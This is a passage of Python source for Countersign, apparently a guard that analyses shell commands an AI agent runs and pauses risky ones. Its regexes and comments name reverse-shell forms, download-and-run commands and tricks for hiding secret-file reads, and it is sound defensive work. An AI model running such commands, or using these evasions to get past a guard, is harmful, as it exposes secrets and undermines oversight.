def is_secret_path(path: str, policy: dict) -> bool:
    """True when the path names a secret file, as written or as the shell and the file system will resolve it:
    `.e?v`, `.en*` and `.{e,x}nv` all reach .env, and so does a link to it."""
    if not path or path.startswith("-") or "://" in path:
        return False
    if _is_secret_name(path, policy):
        return True
    # A POSIX shell drops a backslash outside quotes: `cat .e\nv` and `cat \.env` read .env. (Checked as well as the
    # path as written, where a backslash separates folders on Windows.)
    if "\\" in path and _is_secret_name(path.replace("\\", ""), policy):
        return True
    if not policy.get("_cwd"):
        return False
    try:
        return any(_is_secret_name(n, policy) for n in _resolved_names(path, policy))
    except Exception:
        return False


_GLOB_CHARS = re.compile(r"[*?\[]")


def _expand_braces(word: str, limit: int = 64) -> list:
    """`a{b,c}d` -> [abd, acd], as the shell expands a brace list before the command runs (plain lists, any nesting)."""
    m = re.search(r"\{([^{}]*,[^{}]*)\}", word)
    if not m:
        return [word]
    out = []
    for part in m.group(1).split(","):
        out.extend(_expand_braces(word[:m.start()] + part + word[m.end():], limit))
        if len(out) >= limit:
            break
    return out[:limit]


def _glob_hits(folder: Path, pattern: str, dotglob: bool) -> list:
    """Names in `folder` the shell would put in place of `pattern`. Its wildcards don't reach a name starting with a
    dot unless the pattern starts with one (or dotglob is on); a bracket that lists a dot is let through, to be safe."""
    try:
        names = os.listdir(folder)[:5000]
    except OSError:
        return []
    dot_ok = dotglob or pattern.startswith(".") or (pattern.startswith("[") and "." in pattern.split("]", 1)[0])
    return [n for n in names if (dot_ok or not n.startswith(".")) and fnmatch.fnmatchcase(n, pattern)]


def _resolved_names(path: str, policy: dict) -> list:
    """What a path argument really names once the shell and the file system have had their say: brace lists and
    wildcards expanded against the folder, symbolic links followed, and a hard link matched to a secret file by inode."""
    raw = path.strip().strip("\"'")
    if not raw or raw.startswith("-") or "://" in raw or len(raw) > 4096:
        return []
    base = _cwd(policy)
    out = []
    for word in _expand_braces(raw):
        p = Path(os.path.expanduser(word))
        full = p if p.is_absolute() else base / p
        if _GLOB_CHARS.search(p.name):
            found = [full.parent / n for n in _glob_hits(full.parent, p.name, bool(policy.get("_dotglob")))]
        else:
            found = [full]
        for f in found:
            out.append(str(f))
            try:
                if f.is_symlink():
                    out.append(str(f.resolve()))
                elif f.is_file():
                    st = f.stat()
                    if st.st_nlink > 1:                        # a hard link: another name for the same file
                        out.extend(_same_file_names(f, st, policy))
            except OSError:
                pass
    return out


def _same_file_names(f: Path, st, policy: dict) -> list:
    """Other names (in this folder and the project folder) of the file `f`, when they are secret files."""
    hits = []
    for folder in {f.parent, _cwd(policy)}:
        try:
            names = os.listdir(folder)[:2000]
        except OSError:
            continue
        for n in names:
            if not _is_secret_name(n, policy):
                continue
            try:
                other = (folder / n).stat()
            except OSError:
                continue
            if other.st_ino == st.st_ino and other.st_dev == st.st_dev and st.st_ino:
                hits.append(str(folder / n))
    return hits


def _host(url: str) -> str:
    m = re.match(r"^[a-z][a-z0-9+.-]*://(?:[^@/]+@)?([^/:?#]+)", url, re.I)
    return m.group(1).lower() if m else ""


def _is_local(host: str) -> bool:
    # This computer only, by address or by the one name that always means it (*.localhost). A .local name is another
    # machine on the network; a .test name points wherever a hosts file or local DNS says, a team's server included.
    return (not host) or host in ("localhost", "127.0.0.1", "0.0.0.0", "::1", "[::1]") or host.endswith(".localhost")


def _describe(paths: list) -> str:
    paths = [p for p in paths if p]
    if not paths:
        return "the files listed"
    shown = ", ".join("`" + _shown(p) + "`" for p in paths[:3])
    return shown + (f" and {len(paths) - 3} more" if len(paths) > 3 else "")


def _git_restore_note(paths: list) -> str:
    target = " ".join(paths[:3]) if paths else "<file>"
    return f"If it is in git: `git restore {target}`. Otherwise none: deleted files skip the Recycle Bin and Trash."


class Analysis:
    def __init__(self):
        self.findings = []      # dicts: cat, why, undo
        self.teach = []         # glossary keys, e.g. "git status", "grep -n"
        self.evidence = None    # "test" | "check" | "build" | "run" | "browser" | "http"
        self.source = ""        # the command as given (here-document bodies included)
        self.git_branch = None  # the branch a `git switch`/`git checkout` earlier in the same command moved to
        self.depth = 0          # how deep inside other commands this one is (bash -c, scripts, package scripts)
        self.heredocs = []      # (the line that feeds it, the text) for each here-document
        self.made_files = set() # files an earlier part of the same command writes or downloads
        self.downloaded = set()
        self.staged = []        # what an earlier `git add` in the same command stages (not staged yet when it is read)
        self.copies = {}        # `cp X Y` earlier in the same command: Y -> X
        self.readers = []       # earlier parts of the same command that print a file's contents (cat x, dd if=x)
        self.chain = []         # (op, segment with known variables put in) for each earlier part of the same command
        self.unknown = []       # programs Countersign has no rules for (shown in the report)

    def add(self, cat: str, why: str, undo: str | None = None, **extra) -> None:
        """extra: rule (the policy key that decides it), level (git reversibility level), detail (lines for the pause)."""
        if not any(f["cat"] == cat and f["why"] == why for f in self.findings):
            self.findings.append({"cat": cat, "why": why, "undo": undo, **{k: v for k, v in extra.items() if v is not None}})

    def learn(self, key: str) -> None:
        key = key.strip()
        if key and key not in self.teach and len(self.teach) < 8:
            self.teach.append(key)

    def proof(self, kind: str) -> None:
        if not self.evidence:
            self.evidence = kind

    def top(self) -> dict | None:
        return max(self.findings, key=lambda f: LEVEL[f["cat"]]) if self.findings else None


_HEREDOC_RE = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1")
_INLINE_DELETE_RE = re.compile(r"rmtree|os\.remove|os\.unlink|\bunlink\(|fs\.rm|rimraf|\brm\s+-[a-zA-Z]*r|drop\s+table|truncate\s+table", re.I)


def strip_heredocs(command: str):
    """Takes here-document bodies (<<'EOF' ... EOF) out of a command: they are data, not commands.
    Returns (the command without the bodies, [(the line that feeds a body, the body)])."""
    lines = command.split("\n")
    kept, bodies, i = [], [], 0
    while i < len(lines):
        line = lines[i]
        kept.append(line)
        m = _HEREDOC_RE.search(line) if "<<" in line else None
        i += 1
        if m:
            end = m.group(2)
            body = []
            while i < len(lines) and lines[i].strip() != end:
                body.append(lines[i])
                i += 1
            i += 1                                   # the closing delimiter
            bodies.append((line, "\n".join(body)))
    return "\n".join(kept), bodies


_DEADLINE = [0.0]       # when reading the current command must stop: a hook past its time limit lets the command run unread
READ_SECONDS = 6.0


# ── variables and folders carried across the parts of one command ───────────────
# `f=data/customers.csv; : > "$f"` empties the file just as `: > data/customers.csv` does, and `cd private && rm x`
# deletes private/x. Literal values are put in place before each part is read; a value worked out at run time can't
# be, so using it as a file to write or delete pauses, and a value decoded at run time (base64 -d, xxd -r, printf
# '\x2e…') pauses wherever it is used: decoding a name is a way of hiding it.
_ASSIGN_WORDS = {"export", "declare", "local", "readonly", "typeset"}
_ASSIGNMENT = re.compile(r"([A-Za-z_]\w*)(\+?)=(.*)\Z", re.S)
_VAR_USE = re.compile(r"\$\{([A-Za-z_]\w*)([^}]*)\}|\$([A-Za-z_]\w*)")
_COMPUTED_ASSIGN = re.compile(r"(?:^|[\s;&|(])(?:(?:export|declare|local|readonly|typeset)\s+(?:-\w+\s+)*)?([A-Za-z_]\w*)\+?=\"?(\$\(|`|\$')")
_HARMLESS_OUTPUT = re.compile(r"\s*(?:date|uuidgen|seq|expr|pwd|uname|arch|nproc|whoami|hostname|id|tty|mktemp|basename|dirname|"
                              r"git\s+(?:rev-parse|describe|branch\s+--show-current))\b[^|;&<>`$]*\Z")
_DECODES = re.compile(r"(?i)\bbase(?:64|32|nc)\b[^|;&]*\s-(?:\w*d\w*|-decode)\b|\bxxd\b[^|;&]*\s-\w*r|\bopenssl\b[^|;&]*\s-d\b|"
                      r"\buudecode\b|(?<![\w.-])rev(?![\w.-])|(?<![\w.-])tr(?![\w.-])[^|;&]*['\"]?[a-z]-[a-z]|\\x[0-9a-f]{2}|\\[0-7]{3}|%b|\becho\s+-\w*e|\$'|"
                      r"\b(?:python[\d.]*|perl|ruby|node|php|bash|sh|zsh)\s+(?:-\w+\s+)*-\w*[cer]\b|(?<![\w.-])(?:dc|bc)(?![\w.-])|\bgzip\s+-d|\bzcat\b")
_PRINTERS = {"echo", "printf", "test", "[", "[[", "true", "false", ":", "read", "export", "declare", "local", "readonly", "typeset",
             "write-host", "write-output", "unset", "shift", "return", "exit", "let", "set", "shopt", "return"}
_PATH_WRITERS = {"rm", "rmdir", "unlink", "shred", "truncate", "mv", "cp", "ln", "tee", "dd", "install", "chmod", "chown", "rsync",
                 "touch", "sqlite3", "cd", "pushd", "srm", "wipe", "del", "remove-item", "set-content", "out-file", "copy-item",
                 "move-item", "sed", "perl", "patch", "source", "."}
_REDIRECT_BEFORE = re.compile(r"(?:\d?>>?|&>>?|>\||\d?<>|<)\s*\"?\Z")
_CD_WORDS = {"cd", "pushd", "chdir", "set-location", "sl"}


def _trim(value: str, modifier: str):
    """${f%.csv}, ${f#./}, ${f:-x}, ${f/a/b} worked out for a known value; None for anything else."""
    if not modifier:
        return value
    m = re.fullmatch(r"(%%|%|##|#)(.*)", modifier, re.S)
    if m and not re.search(r"[$`]", m.group(2)):
        op, pat = m.groups()
        spans = range(len(value), -1, -1) if op in ("%", "##") else range(0, len(value) + 1)
        for k in spans:
            if op in ("%", "%%") and fnmatch.fnmatchcase(value[k:], pat):
                return value[:k]
            if op in ("#", "##") and fnmatch.fnmatchcase(value[:k], pat):
                return value[k:]
        return value
    m = re.fullmatch(r":?[-=](.*)", modifier, re.S)
    if m:
        return value
    m = re.fullmatch(r"(//?)([^/$`]*)/([^/$`]*)", modifier)
    if m and m.group(2):
        return value.replace(m.group(2), m.group(3), -1 if m.group(1) == "//" else 1)
    return None


class _ShellState:
    """Variables set and folders entered by the parts of one command read so far."""

    def __init__(self, policy: dict):
        self.policy = policy
        self.vars = {}             # name -> ("literal", [values]) | ("computed", how) | ("decoded", how)
        self.start = str(policy.get("_cwd") or "")
        self.computed = {}         # names given run-time values anywhere in the command, worst first
        self.checked = False

    def _prescan(self, a, source: str) -> None:
        """Names given a value worked out at run time ($( … ), ` … `, $'…'), and decoded names used inline."""
        self.checked = True
        # Single-quoted text blanked to spaces (same length), so an assignment written inside quotes is not taken for one
        shell = re.sub(r"'[^'\n]*'", lambda q: "'" + " " * (len(q.group(0)) - 2) + "'", source)
        rank = {"harmless": 0, "computed": 1, "decoded": 2}
        for m in _COMPUTED_ASSIGN.finditer(shell):
            name, opener = m.group(1), m.group(2)
            body = ""
            if opener in ("$(", "`"):
                sm = (_SUBST if opener == "$(" else _BACKTICK).match(shell, m.start(2))
                body = source[sm.start(1):sm.end(1)] if sm else source[m.end(2):m.end(2) + 200]
            if opener == "$'" or _DECODES.search(body):
                state = ("decoded", body.strip()[:50] or "$'…'")
            elif _HARMLESS_OUTPUT.match(body):
                state = ("harmless", body.strip()[:50])
            else:
                state = ("computed", body.strip()[:50])
            if rank[state[0]] >= rank[self.computed.get(name, ("harmless",))[0]]:
                self.computed[name] = state
        # $( … ) that decodes a name, used as a file or an argument: rm "$(echo ZGF0YQ== | base64 -d)"
        for sm in list(_SUBST.finditer(shell)) + list(_BACKTICK.finditer(shell)):
            if not _DECODES.search(source[sm.start(1):sm.end(1)]):
                continue
            before = shell[:sm.start()]
            start = max(before.rfind(c) for c in (";", "&", "|", "\n", "(")) + 1
            head = before[start:]
            words = _command_words(head.rstrip('"')) if head.strip() else []
            if re.search(r"^\s*[A-Za-z_]\w*\+?=\"?\Z", head) or (words and re.fullmatch(r"(?:export|declare|local|readonly|typeset)", words[0])
                                                                and re.search(r"=\"?\Z", head)):
                continue                           # an assignment: weighed where the name is used
            if _REDIRECT_BEFORE.search(head) or (words and _base(words[0]) not in _PRINTERS):
                _unreadable(a, f"works out a name at run time by decoding it (`{sm.group(1).strip()[:50]}`) and uses it as a file or "
                            "an argument, so nobody can read what it touches first")
                return

    def expand(self, a, segment: str) -> list:
        """The segment with the variables known so far put in place: one version per value of a `for` loop variable."""
        if not self.checked:
            self._prescan(a, a.source or segment)
        if "$" not in segment:
            return [segment]
        uses, i, n, quote = [], 0, len(segment), None
        while i < n:
            c = segment[i]
            if quote == "'":
                quote = None if c == "'" else quote
                i += 1
                continue
            if c == "\\" and i + 1 < n:
                i += 2
                continue
            if c == "'" and quote is None:
                quote = "'"
            elif c == '"':
                quote = None if quote == '"' else '"'
            elif c == "$":
                m = _VAR_USE.match(segment, i)
                if m:
                    uses.append((m, quote == '"'))
                    i = m.end()
                    continue
            i += 1
        if not uses:
            return [segment]
        words = _command_words(segment)
        base = _base(words[0]) if words else ""
        count = 1
        for m, _ in uses:
            state = self.vars.get(m.group(1) or m.group(3))
            if state and state[0] == "literal":
                count = max(count, min(len(state[1]), 16))
        many = any(self.vars.get(m.group(1) or m.group(3), ("",))[0] == "literal" and len(self.vars[m.group(1) or m.group(3)][1]) > 16
                   for m, _ in uses)
        variants = []
        for k in range(count + (1 if many else 0)):
            out, last = [], 0
            for m, in_double in uses:
                name, modifier = m.group(1) or m.group(3), m.group(2) or ""
                state = self.vars.get(name) or self.computed.get(name)
                if not state:
                    continue
                if state[0] == "harmless":
                    continue
                if state[0] in ("computed", "decoded"):
                    if k == 0:
                        self._used(a, segment, m, name, state, base)
                    continue
                values = state[1]
                value = " ".join(values) if k == count else values[min(k, len(values) - 1)]
                value = _trim(value, modifier)
                if value is None:
                    if k == 0:
                        self._used(a, segment, m, name, ("decoded", f"${{{name}{modifier}}}"), base)
                    continue
                start, end = m.start(), m.end()
                whole = in_double and start and segment[start - 1] == '"' and end < n and segment[end] == '"'
                if whole:
                    start, end = start - 1, end + 1
                    value = value if re.fullmatch(r"[\w./~@%+=:,*?\[\]-]+", value) else _join([value])
                out.append(segment[last:start] + value)
                last = end
            out.append(segment[last:])
            variants.append("".join(out))
        return list(dict.fromkeys(variants)) or [segment]

    def _used(self, a, segment: str, m, name: str, state: tuple, base: str) -> None:
        target = bool(_REDIRECT_BEFORE.search(segment[:m.start()]))
        if state[0] == "decoded" and (target or base not in _PRINTERS):
            _unreadable(a, f"uses `${name}`, a name decoded at run time (`{state[1]}`), so nobody can read which file or "
                        "value it is first")
        elif state[0] == "computed" and (target and not segment[:m.start()].rstrip(' "').endswith("<") or base in _PATH_WRITERS):
            _unreadable(a, f"writes to, moves or deletes `${name}`, a name only worked out at run time (`{state[1]}`), so "
                        "nobody can tell which file it is first")

    def learn(self, a, segment: str) -> None:
        """Takes in what this part sets: NAME=value, export/declare/local NAME=value, for NAME in …, read NAME <<< …,
        cd DIR."""
        exact = _posix_argv(segment)
        words = [w for w in (list(exact) if exact is not None else _tokens(segment)) if w not in ("(", "{", "!", "do", "then")]
        while words and words[0] in ("time", "-p"):
            words.pop(0)
        if words and words[0] in ("for", "select") and len(words) >= 2 and re.fullmatch(r"[A-Za-z_]\w*", words[1]):
            head = words[0]
            name, values = words[1], words[3:] if len(words) > 2 and words[2] == "in" else []
            if re.search(r"\$\(|`", segment):
                self.vars[name] = self.computed.get(name) or ("computed", segment.split(" in ", 1)[-1][:50])
            elif values and all(not re.search(r"[$`\"']", v) and "\n" not in v for v in values):
                self.vars[name] = ("literal", values[:64])
            return
        toks = _strip_shell_syntax(_tokens(segment))
        while toks and toks[0] == "-p":
            toks.pop(0)
        if not toks or not words:
            return
        # FOO=1 read f <<< x, FOO=1 cd dir: assignments in front of a command are only for that command
        lead = next((k for k, w in enumerate(words) if not _ASSIGNMENT.match(w)), len(words))
        if 0 < lead < len(words) and words[lead] not in _ASSIGN_WORDS:
            words = words[lead:]
            toks = toks[lead:]
        head = words[0]
        rest = words[1:] if head in _ASSIGN_WORDS else words
        if head in _ASSIGN_WORDS:
            rest = [w for w in rest if not w.startswith("-")]
        raw = [t for t in toks if t not in _ASSIGN_WORDS and not t.startswith("-")] if head in _ASSIGN_WORDS else toks
        if rest and all(_ASSIGNMENT.match(w) for w in rest):
            for k, w in enumerate(rest):
                name, plus, value = _ASSIGNMENT.match(w).groups()
                rw = raw[k] if k < len(raw) else w
                if re.search(r"\$\(|`|\$'", rw.split("=", 1)[-1]) or value.startswith("("):
                    self.vars[name] = self.computed.get(name) or ("computed", value[:50])
                    continue
                refs = [self.vars.get(r[0] or r[2]) or self.computed.get(r[0] or r[2]) for r in _VAR_USE.findall(value)]
                worst = [s for s in refs if s and s[0] in ("decoded", "computed")]
                if worst:                          # B="$A" where A was worked out at run time
                    self.vars[name] = next((s for s in worst if s[0] == "decoded"), worst[0])
                    continue
                if plus and self.vars.get(name, ("",))[0] == "literal":
                    value = self.vars[name][1][0] + value
                if re.search(r"[\"'$`\\\n]", value):
                    self.vars.pop(name, None)
                else:
                    self.vars[name] = ("literal", [value])
            return
        if _base(head) in ("read", "mapfile", "readarray"):
            plain, fed = _split_stdin(toks[1:])
            names = [w for w in plain if re.fullmatch(r"[A-Za-z_]\w*", w)]
            texts = [t for kind, t in fed if kind == "text"]
            if _base(head) == "read" and len(names) == 1 and texts and not re.search(r"[$`\"'\\\n]", texts[0]):
                self.vars[names[0]] = ("literal", [texts[0]])
            else:
                for name in names:
                    self.vars[name] = ("computed", f"{head} …")
            return
        if _base(head) == "printf" and "-v" in toks:
            k = toks.index("-v")
            if k + 1 < len(toks):
                self.vars[toks[k + 1]] = ("decoded", "printf -v …")
            return
        cmd = _command_words(segment)
        if cmd and _base(cmd[0]) in _CD_WORDS:
            args = [x for x in (exact[exact.index(cmd[0]) + 1:] if exact and cmd[0] in exact else cmd[1:]) if not x.startswith("-")]
            target = args[0] if args else "~"
            if re.search(r"[$`*?]", target) or target == "-":
                return
            cwd = self.policy.get("_cwd")
            p = Path(os.path.expanduser(target))
            if not p.is_absolute():
                if not cwd:
                    return
                p = Path(cwd) / p
            new = os.path.normpath(str(p))
            alts = list(self.policy.get("_alt_cwds") or ()) + ([cwd] if cwd else [])
            marks = list(self.policy.get("_cd_marks") or ())
            inside = self.start and os.path.normcase(new + os.sep).startswith(os.path.normcase(os.path.normpath(self.start) + os.sep))
            if not inside:
                marks += [new, os.path.realpath(new)]
            self.policy = dict(self.policy, _cwd=new, _alt_cwds=alts[-6:], _cd_marks=marks[-8:])
            _SQL_BASE[0] = Path(new)


def analyse_command(command: str, policy: dict, depth: int = 0) -> Analysis:
    """Reads a shell command (bash, PowerShell or cmd) and works out what it does and how risky it is."""
    if depth == 0:
        _DEADLINE[0] = time.time() + READ_SECONDS
        _LINKED.clear()
        _SQL_BASE[0] = Path(policy.get("_cwd") or project_dir())
    # With dotglob (or GLOBIGNORE set) the shell's wildcards reach dotfiles too: `cat *` then includes .env
    if re.search(r"\bdotglob\b|\bGLOBIGNORE\b", command or "") and not policy.get("_dotglob"):
        policy = dict(policy, _dotglob=True)
    a = Analysis()
    a.source = command or ""
    a.depth = depth
    if _KNOWLEDGE_ERROR:
        _unreadable(a, f"can't be checked: Countersign's knowledge file (bin/countersign_knowledge.json) is missing or broken "
                       f"({_KNOWLEDGE_ERROR[:80]})", "Reinstall Countersign, or restore that file from its repository.")
        return a
    command, bodies = strip_heredocs(command or "")
    a.heredocs = bodies
    for feeder, body in bodies:
        feeding = next((s for _, s in split_segments(feeder) if "<<" in s), feeder)
        words = _command_words(feeding)
        feeder_base = _base(words[0]) if words else ""
        if (feeder_base in SHELLS or feeder_base in ("source", ".", "powershell", "pwsh", "cmd")) and depth < 3:
            _absorb(a, analyse_command(body, policy, depth + 1))
        elif feeder_base in INTERPRETERS:
            _scan_code(a, feeder_base, body, policy, depth, f"the {feeder_base} code it is given")
            if _code_on_stdin(feeder_base, words[1:]):
                _vet_agent_code(a, feeder_base, body, policy, depth, f"the {feeder_base} code it is given")
    segments = split_segments(command)
    prev_base, prev_segment = "", ""
    shell = _ShellState(policy)
    for op, segment in segments:
        if time.time() > _DEADLINE[0]:
            _unreadable(a, "is too long for Countersign to read in time, so nobody has checked all of what it does",
                        "Run it in smaller parts.")
            break
        # Variables set and folders entered earlier in this command: `f=data/x.csv; : > "$f"`, `cd private && rm x`
        variants = shell.expand(a, segment)
        for variant in variants:
            _analyse_segment(a, op, variant, prev_base, shell.policy, depth, prev_segment)
        if op not in ("$(", "`", "<("):
            shell.learn(a, variants[0])
        a.chain.append((op, variants[0] if variants else segment))   # with the variables known so far put in
        words = _command_words(segment)
        prev_base, prev_segment = (_base(words[0]) if words else ""), segment
        # Anything that prints a file can feed a later `| nc host`, also from inside ( …; … ) or two pipes back
        if words and (prev_base in _CONTENT_READERS or prev_base == "dd" or re.search(r"(?<![<0-9])<\s*[^\s<(&]", _unquoted_text(segment))):
            shown = re.sub(r"\s+\d?>>?\s*\S+", "", segment).strip().strip("()").strip()
            a.readers.append(shown[:60])
    for cat, patterns in (policy.get("rules") or {}).items():
        for pattern in patterns or []:
            try:
                if cat in LEVEL and re.search(pattern, command, re.I):
                    a.add(cat, f"matches your rule `{pattern}`")
            except re.error:
                pass
    if not a.findings:
        a.add("read", "looks things up without changing anything")
    return a


def _analyse_segment(a: Analysis, op: str, segment: str, prev_base: str, policy: dict, depth: int, prev_segment: str = "") -> None:
    # The command inside shell syntax: ( cmd ), { cmd; }, if …; then cmd; fi, ! cmd, for …; do cmd; done
    raw = _strip_shell_syntax(_tokens(segment))
    if not raw:
        return
    text = segment
    unq = _unquoted_text(segment)
    a.op = op

    if re.search(r"\$\{?IFS\b", unq):
        _unreadable(a, "uses $IFS in place of spaces, which hides what it runs")
        return

    # Environment dumps: `env` or `printenv` with nothing to run (also behind sudo, FOO=1, nohup…)
    shown = _peel(raw, keep=("env", "printenv"))
    if shown and _base(shown[0]) in ("env", "printenv") and all(re.match(r"^[A-Za-z_]\w*=", x) or x.startswith("-") for x in shown[1:]):
        a.add("secrets", "prints every environment variable; these often hold keys and passwords",
              "Nothing to undo, but anything printed is now in the AI's context.")
        a.learn(_base(shown[0]))
        return
    if re.search(r"(?i)(^|\s)(gci|ls|dir|get-childitem)\s+env:", segment) or re.fullmatch(r"(?i)\s*set\s*", segment):
        a.add("secrets", "prints every environment variable; these often hold keys and passwords")
        return

    # Wrappers and VAR=value prefixes (sudo -u root, nice -n 10, setsid, flock LOCK, timeout 60, su -c '…')
    t = _peel(raw, a, policy, depth, segment=segment)
    if not t:
        return
    # Output redirections are not words the program gets (`sh >/dev/null 2>&1` still reads its program from the pipe)
    t = _drop_redirects(t)
    if not t:
        return
    if _base(t[0]) == "printenv" and all(re.match(r"^[A-Za-z_]\w*=", x) or x.startswith("-") for x in t[1:]):
        a.add("secrets", "prints every environment variable; these often hold keys and passwords",
              "Nothing to undo, but anything printed is now in the AI's context.")
        return
    # A program name that only exists at run time ($x, $(which rm), {rm,-rf,x}) can't be read
    word = t[0]
    if re.search(r"[$`]", word) or (word.startswith("{") and "," in word):
        _unreadable(a, f"picks the program to run at run time (`{word[:40]}`), so nobody can read what it does first")
        return
    if re.search(r"['\"]", word):
        t[0] = re.sub(r"['\"]", "", word)                  # r''m, r"m": the shell joins the pieces into one name
    elif re.fullmatch(r"[\w\\]+", word) and "\\" in word[1:]:
        t[0] = word.replace("\\", "")                      # r\m
    # A program run by its path must be installed software or the project's own: a copy of git saved in /tmp under
    # another name is weighed as git, and a program nobody can vouch for pauses
    named = _program_by_path(a, t[0], policy)
    if named is False:
        return
    if named:
        t = [named] + t[1:]
    base = _base(t[0])
    args = t[1:]
    flags = [x for x in args if x.startswith("-")]
    a.learn(base)
    for flag in (flags[:4] if base != "git" else []):     # git is taught by sub-command instead
        flag = flag.split("=", 1)[0]
        if re.match(r"-[A-Za-z]", flag) and len(flag) > 2 and re.search(r"[^A-Za-z]", flag[2:]):
            flag = flag[:2]          # a value glued to a short option (-p<password>, -P3306, -j8): keep the option, never the value
        if 1 < len(flag) <= 24 and not re.fullmatch(r"-\d+", flag):
            a.learn(f"{base} {flag}")

    # Code fetched from the internet straight into a shell
    if op == "|" and (base in SHELLS or base in INTERPRETERS or base in ("iex", "invoke-expression", "pwsh", "powershell")) \
            and prev_base in DOWNLOADERS:
        a.add("destructive", "runs code downloaded from the internet without anyone reading it first",
              "None. Save the script to a file and read it before running it.")
    if re.search(r"(?i)\b(iex|invoke-expression)\b.*\b(iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|net\.webclient)\b", text):
        a.add("destructive", "runs code downloaded from the internet without anyone reading it first",
              "None. Save the script to a file and read it before running it.")
    # Reverse shells
    if re.search(r"/dev/tcp/|\bbash\s+-i\s*>&|\b(nc|ncat|netcat)\b.*\s-(e|c)\s", text):
        a.add("destructive", "opens a connection that lets another computer control this one",
              "Close the connection and check what ran.")

    # eval: its words are run as a command
    if base == "eval":
        body = " ".join(args)
        if re.search(r"[$`]", body):
            _unreadable(a, "runs text with `eval` that is only put together at run time, so nobody can read it first")
        elif depth < 3:
            _absorb(a, analyse_command(body, policy, depth + 1))
        return
    # A shell or interpreter that takes its program from the previous command's output (… | sh, … | python -)
    reads_stdin = op == "|" and prev_base not in DOWNLOADERS and (
        (base in SHELLS and not any(re.fullmatch(r"-[a-zA-Z]*c[a-zA-Z]*", x) for x in args)
         and all(x.startswith("-") for x in args if x != "-"))
        or (base in INTERPRETERS and not any(x.lower() in ("-c", "-e", "-r", "--eval", "-m") for x in args)
            and all(x.startswith("-") or x == "-" for x in args))
        or base in ("iex", "invoke-expression"))
    if reads_stdin:
        before = _command_words(prev_segment)
        feeder = _base(before[0]) if before else ""
        if feeder in ("echo", "printf", "write-output") and not re.search(r"[$`]", prev_segment):
            literal = " ".join(x for x in before[1:] if not x.startswith("-"))
            if base in SHELLS or base in ("iex", "invoke-expression"):
                if depth < 3:
                    _absorb(a, analyse_command(literal, policy, depth + 1))
            else:
                _scan_code(a, base, literal, policy, depth, f"the {base} code it is given")
        elif feeder in ("cat", "type", "gc", "get-content") and len(before) > 1:
            _run_script(a, next((x for x in before[1:] if not x.startswith("-")), before[-1]), policy, depth,
                        "shell" if base in SHELLS else base)
        else:
            _unreadable(a, f"runs whatever `{feeder or 'the previous command'}` prints as a {base} program, so nobody can read it first")
        return
    # A script produced at run time: bash <(curl …), source <(…)
    if (base in SHELLS or base in ("source", ".")) and "<(" in text:
        if re.search(r"(?i)<\(\s*(curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod|aria2c)\b", text):
            a.add("destructive", "runs code downloaded from the internet without anyone reading it first",
                  "None. Save the script to a file and read it before running it.")
        else:
            _unreadable(a, "runs a script made at run time (`<( … )`), so nobody can read it first")
        return

    # Shells running a command string: -c, and combined forms such as -lc, -ec, -xc
    shell_flag = next((i for i, x in enumerate(args) if re.fullmatch(r"-[a-zA-Z]*c[a-zA-Z]*", x) and not x.startswith("--")), None) \
        if base in SHELLS else None
    if shell_flag is not None:
        if shell_flag + 1 < len(args) and depth < 3:
            inner = args[shell_flag + 1]
            exact = _posix_argv(segment)                   # the string exactly as the shell gets it ('"'"' joined)
            if exact:
                k = next((i for i, x in enumerate(exact) if re.fullmatch(r"-[a-zA-Z]*c[a-zA-Z]*", x) and _base(exact[0]) != x), None)
                if k is not None and k + 1 < len(exact):
                    inner = exact[k + 1]
            if re.search(r"\$\(|`", inner):
                _unreadable(a, "runs a command that is put together at run time (`$( … )` inside `-c`), so nobody can read it first")
            _absorb(a, analyse_command(inner, policy, depth + 1))
        return
    if base in SHELLS or base in ("source", "."):
        rest, fed = _split_stdin(args)
        script = next((x for x in rest if not x.startswith("-")), None)
        stdin = ("-", "/dev/stdin", "/dev/fd/0", "/proc/self/fd/0")
        # The commands come in on standard input: bash < wipe.sh, bash -s < wipe.sh, bash <<< "…", source /dev/stdin <<< "…"
        if fed and (script in stdin or (base in SHELLS and (script is None or any(re.fullmatch(r"-[a-zA-Z]*s[a-zA-Z]*", x)
                                                                                     for x in rest)))):
            for kind, value in fed:
                if kind == "file":
                    _run_script(a, value, policy, depth, "shell")
                elif depth < 3:
                    _absorb(a, analyse_command(value, policy, depth + 1))
                else:
                    _unreadable(a, "runs commands nested too deep to read")
            if not any(f["cat"] not in ("read", "run") for f in a.findings):
                a.add("run", "runs the commands it is given on its input")
                a.proof("run")
            return
        if script:
            _run_script(a, script, policy, depth, "shell")
            if not any(f["cat"] not in ("read", "run") for f in a.findings):
                a.add("run", f"runs the script `{script}`")
                a.proof("run")
            return

    # Checks that hold whatever the program
    joined = " ".join(t)
    wipe = _FRAMEWORK_WIPE.search(joined)
    if wipe:
        a.add("destructive", f"empties or drops the whole database (`{wipe.group(1)}`)", _BACKUP_UNDO)
    if _SECRET_COMMANDS.match(joined):
        a.add("secrets", f"prints stored secrets (`{' '.join(t[:3])}`); they would reach the AI",
              "Nothing to undo once printed. Change the secret if it matters.")
    if base in ("echo", "printf", "write-host", "write-output", "print"):
        named = [m.group(1) for m in _SECRET_VAR.finditer(" ".join(args))]
        if named:
            a.add("secrets", f"prints the secret variable `{named[0]}`; its value would reach the AI",
                  "Nothing to undo once printed.")
    tunnel = base in _TUNNELS or (base in ("npx", "pnpx", "bunx", "pnpm", "yarn") and args and _base(args[0]) in _TUNNELS) \
        or (base == "ssh" and any(x in ("-R",) or x.startswith("-R") for x in args)) or (base == "tailscale" and "funnel" in args)
    if tunnel:
        a.add("exfiltration", "opens a public address that reaches this computer, so anyone with the link can use what it serves",
              "Stop the program (Ctrl+C) and close the address.")
    if base in ("http-server", "serve", "live-server") or (base in ("npx", "pnpx", "bunx") and args and args[0] in ("http-server", "serve", "live-server")):
        if not _LOOPBACK.search(" ".join(args)):
            a.add("exfiltration", "serves this folder (including any `.env`) to every computer on the network",
                  "Stop the server; add `-a 127.0.0.1` to keep it on this computer.")
    if re.search(r"(?i)\bufw\s+disable\b|\biptables\s+(-F|--flush)\b|\biptables\s+-P\s+INPUT\s+ACCEPT|advfirewall\s+set\s+\w+\s+state\s+off|"
                 r"Set-NetFirewallProfile\b.*-Enabled\s+\$?False|\bsetenforce\s+0\b|Set-MpPreference\b.*-Disable\w+\s+\$?true|"
